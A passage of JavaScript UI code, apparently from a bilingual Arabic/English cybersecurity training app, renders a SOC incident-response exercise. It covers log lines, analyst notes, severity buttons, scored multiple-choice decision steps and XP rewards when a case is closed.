        { style: { display: 'flex', flexDirection: 'column', gap: '0.55rem' } },
        isAr ? el('div', { className: 'soc-sev-legend' }, el('span', { className: 'ret-note-text' }, 'دليل الرموز: '), el('bdi', { dir: 'ltr', className: 'text-mono', style: { color: '#fda4af' } }, 'CRIT'), el('span', { className: 'ret-note-text' }, 'حرج · '), el('bdi', { dir: 'ltr', className: 'text-mono', style: { color: '#fcd34d' } }, 'WARN'), el('span', { className: 'ret-note-text' }, 'تحذير · '), el('bdi', { dir: 'ltr', className: 'text-mono', style: { color: '#7dd3fc' } }, 'INFO'), el('span', { className: 'ret-note-text' }, 'معلومة')) : null,
        el(
          'div',
          { className: 'soc-logs-stack', dir: 'ltr' },
          step.logs.map((lg) => el('div', { className: `soc-log-line soc-log-line--${lg.sev.toLowerCase()} text-mono` }, el('span', { className: 'soc-log-tag soc-tip', title: sevMap[lg.sev] || lg.sev, 'data-tip': sevMap[lg.sev] || lg.sev }, lg.sev), el('span', { className: 'soc-log-msg' }, lg.text)))
        )
      );
    }

    const handlePickOption = (optIdx) => {
      if (hasAnswered) return;
      selectedOptionIdx = optIdx;
      const opt = step.options[optIdx];
      score = Math.max(0, Math.min(100, score + (opt.scoreDelta || 0)));
      decisionLog.push({ stage: isAr ? step.stageAr : step.stageEn, choice: isAr ? opt.ar : opt.en, correct: opt.correct });
      draw();
    };

    const handleNextStep = () => {
      if (stepIdx < activeCase.steps.length - 1) {
        stepIdx += 1;
        selectedOptionIdx = null;
        pktFilter = 'all';
        selectedPacketNo = activeCase.steps[stepIdx]?.packets?.[0]?.no || 1;
        draw();
      } else {
        completedScreen = true;
        const firstSolve = !socData.solvedIds.includes(activeCase.id);
        if (firstSolve) socData.solvedIds.push(activeCase.id);
        socData.bestScores[activeCase.id] = Math.max(Number(socData.bestScores[activeCase.id] || 0), score);
        saveSocState(storageKey, socData);
        if (firstSolve) {
          grantUniqueReward({
            sourceType: 'soc',
            sourceId: activeCase.id,
            actionType: 'ctf',
            titleAr: `إغلاق قضية SOC: ${activeCase.ar.title}`,
            titleEn: `Closed SOC Incident: ${activeCase.en.title}`,
            xpGain: activeCase.xp
          });
          if (onStateChange) onStateChange();
        }
        draw();
      }
    };

    root.append(
      alertQueueBar,
      caseCards,
      el(
        'div',
        { className: 'soc-layout' },
        el(
          'section',
          { className: 'cyber-card soc-evidence-card' },
          el('div', { className: 'cyber-card__header' }, el('div', { className: 'cyber-card__title-group' }, el('div', { className: 'cyber-card__icon' }, createIcon('activity')), el('div', {}, el('span', { className: 'ret-note-text' }, isAr ? activeCase.ar.category : activeCase.en.category), el('h3', { className: 'ret-section-heading' }, isAr ? step.artifactTitleAr : step.artifactTitleEn))), el('bdi', { dir: 'ltr', className: 'cyber-badge cyber-badge--neutral text-mono', style: { color: scoreColor, borderColor: scoreColor } }, `SOC Score: ${score}%`)),
          el('div', { className: 'layer-progress-bar' }, el('div', { className: 'layer-progress-bar__fill', style: { width: `${score}%`, background: scoreColor } })),
          artifactBody,
          el(
            'div',
            { className: 'auth-field' },
            el('span', { className: 'auth-label' }, isAr ? 'ملاحظات المحلل (تظهر في تقرير الإغلاق):' : 'Analyst Investigation Notes:'),
            el('textarea', {
              className: 'chef-textarea',
              rows: 2,
              value: analystNotes,
              placeholder: isAr ? 'سجّل مؤشرات الاختراق أو ملاحظاتك هنا...' : 'Note suspicious IPs, processes, or hashes...',
              onInput: (e) => { analystNotes = e.target.value; }
            })
          )
        ),
        el(
          'section',
          { className: 'cyber-card soc-decision-card' },
          el('div', { className: 'cyber-card__header' }, el('span', { className: 'cyber-badge cyber-badge--purple' }, isAr ? step.stageAr : step.stageEn), el('bdi', { dir: 'ltr', className: 'ret-note-text text-mono' }, `${stepIdx + 1} / ${activeCase.steps.length}`)),
          el('div', { className: 'soc-steps-rail', 'aria-hidden': 'true' }, activeCase.steps.map((_, i) => el('span', { className: i < stepIdx ? 'soc-step-dot soc-step-dot--done' : i === stepIdx ? 'soc-step-dot soc-step-dot--active' : 'soc-step-dot' }))),
          stepIdx === 0
            ? el(
                'div',
                { className: 'lab-presets-row' },
                el('span', { className: 'ret-note-text' }, isAr ? 'تحديد خطورة الحادث:' : 'Classify Severity:'),
                ['CRITICAL', 'HIGH', 'MEDIUM'].map((sev) =>
                  el(
                    'button',
                    {
                      type: 'button',
                      className: analystSeverity === sev ? 'cyber-btn cyber-btn--secondary cyber-btn--sm text-mono' : 'cyber-btn cyber-btn--ghost cyber-btn--sm text-mono',
                      onClick: () => { analystSeverity = sev; draw(); }
                    },
                    sev
                  )
                )
              )
            : null,
          el('p', { className: 'p2-quiz-q-title' }, isAr ? step.promptAr : step.promptEn),
          el('div', { className: 'p2-quiz-options', style: { gridTemplateColumns: '1fr' } }, step.options.map((opt, idx) => {
            let cls = 'p2-quiz-opt';
            if (hasAnswered) {
              if (opt.correct) cls += ' p2-quiz-opt--correct';
              else if (idx === selectedOptionIdx) cls += ' p2-quiz-opt--wrong';
            }
            return el('button', { type: 'button', className: cls, disabled: hasAnswered, onClick: () => handlePickOption(idx) }, `${String.fromCharCode(65 + idx)}. ${isAr ? opt.ar : opt.en}`);
          })),
          hasAnswered && chosenObj
            ? el('div', { className: chosenObj.correct ? 'p2-quiz-explain p2-quiz-explain--ok' : 'p2-quiz-explain p2-quiz-explain--err', role: 'status' }, el('strong', {}, chosenObj.correct ? (isAr ? 'قرار سليم: ' : 'Correct Decision: ') : (isAr ? 'تحذير محلل SOC: ' : 'SOC Warning: ')), el('span', {}, isAr ? chosenObj.feedbackAr : chosenObj.feedbackEn))
            : null,
          hasAnswered
            ? el('div', { className: 'cyber-card__footer' }, el('span', { className: 'ret-note-text' }, isAr ? `التقييم الحالي: ${score}%` : `Current Score: ${score}%`), el('button', { type: 'button', className: 'cyber-btn cyber-btn--primary ret-btn', onClick: handleNextStep }, el('span', {}, stepIdx < activeCase.steps.length - 1 ? (isAr ? 'المرحلة التالية' : 'Next Stage') : (isAr ? 'إنهاء وإصدار التقرير' : 'Close Incident & Report')), createIcon(nextArrow)))
            : null
        )
      )
    );
    refreshIcons();
  };

  draw();
  return root;
}